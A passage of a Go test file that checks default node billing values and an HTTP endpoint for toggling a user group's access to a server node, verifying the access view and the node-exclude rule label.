	if n.Currency != "₽" || n.CostPeriod != "month" || n.CostEvery != 1 || n.TrafficCount != "both" || n.Used != 0 || n.PeriodFrom <= 0 || n.PeriodTo <= n.PeriodFrom {
		t.Fatalf("unexpected default node billing on clean install: %+v", n)
	}
	if parsed.Margin <= 0 || parsed.Remind <= 0 {
		t.Fatalf("unexpected billing metadata: margin=%d remindDays=%d", parsed.Margin, parsed.Remind)
	}
}

func TestNodeGroupAccessToggleHTTP(t *testing.T) {
	c, svc, pw := newServer(t)
	ctx := t.Context()

	wLogin := c.do("POST", "/api/login", fmt.Sprintf(`{"login":"boss","password":%q}`, pw), true)
	if wLogin.Code != 200 {
		t.Fatalf("login failed: %d %s", wLogin.Code, wLogin.Body.String())
	}

	node, _, err := svc.CreateNode(ctx, service.ActorCLI, service.NodeInput{Name: "Germany", Code: "DE", Country: "DE", Domain: "de.example.com"})
	if err != nil {
		t.Fatal(err)
	}
	mainGroup, err := svc.GroupByName(ctx, "Основная")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.CreateUser(ctx, service.ActorCLI, service.CreateUserInput{Username: "alice", GroupIDs: []int64{mainGroup.ID}}); err != nil {
		t.Fatal(err)
	}

	// Disable Основная on DE via the node access toggle endpoint.
	wOff := c.do("PUT", fmt.Sprintf("/api/nodes/%d/access/groups/%d", node.ID, mainGroup.ID), `{"enabled":false}`, true)
	if wOff.Code != 200 {
		t.Fatalf("PUT disable failed: %d %s", wOff.Code, wOff.Body.String())
	}

	// GET /api/nodes/{id}/access reports excluded=true and hasAccess=false, 0 effective users.
	wAccess := c.do("GET", fmt.Sprintf("/api/nodes/%d/access", node.ID), "", false)
	if wAccess.Code != 200 {
		t.Fatalf("GET node access failed: %d %s", wAccess.Code, wAccess.Body.String())
	}
	var view service.NodeAccessView
	if err := json.Unmarshal(wAccess.Body.Bytes(), &view); err != nil {
		t.Fatal(err)
	}
	if len(view.Groups) != 1 || !view.Groups[0].ViaAll || !view.Groups[0].Excluded || view.Groups[0].HasAccess || view.TotalUsers != 0 {
		t.Fatalf("unexpected NodeAccess after disable: %+v", view)
	}

	// GET /api/groups returns the node_exclude rule with the formatted node label.
	wGroups := c.do("GET", "/api/groups", "", false)
	if wGroups.Code != 200 {
		t.Fatalf("GET groups failed: %d %s", wGroups.Code, wGroups.Body.String())
	}
	var groups []struct {
		ID    int64 `json:"id"`
		Rules []struct {
			Kind  string `json:"kind"`
			RefID int64  `json:"refId"`
			Label string `json:"label"`
		} `json:"rules"`
	}
	if err := json.Unmarshal(wGroups.Body.Bytes(), &groups); err != nil {
		t.Fatal(err)
	}
	foundExclude := false
	for _, g := range groups {
		if g.ID != mainGroup.ID {
			continue
		}
		for _, r := range g.Rules {
			if r.Kind == store.AccessNodeExclude && r.RefID == node.ID && strings.Contains(r.Label, "Germany") && strings.Contains(r.Label, "(DE)") {
				foundExclude = true
			}
		}
	}
	if !foundExclude {
		t.Fatalf("expected labeled node_exclude rule in GET /api/groups, got %s", wGroups.Body.String())
	}

	// Re-enable Основная on DE -> excluded=false, hasAccess=true, alice is back.
	wOn := c.do("PUT", fmt.Sprintf("/api/nodes/%d/access/groups/%d", node.ID, mainGroup.ID), `{"enabled":true}`, true)
	if wOn.Code != 200 {
		t.Fatalf("PUT enable failed: %d %s", wOn.Code, wOn.Body.String())
	}
	wAccess2 := c.do("GET", fmt.Sprintf("/api/nodes/%d/access", node.ID), "", false)
	if wAccess2.Code != 200 {
		t.Fatalf("GET node access after re-enable failed: %d %s", wAccess2.Code, wAccess2.Body.String())
	}
	var view2 service.NodeAccessView
	if err := json.Unmarshal(wAccess2.Body.Bytes(), &view2); err != nil {
		t.Fatal(err)
	}
	if len(view2.Groups) != 1 || view2.Groups[0].Excluded || !view2.Groups[0].HasAccess || view2.TotalUsers != 1 {
		t.Fatalf("unexpected NodeAccess after re-enable: %+v", view2)
	}
}
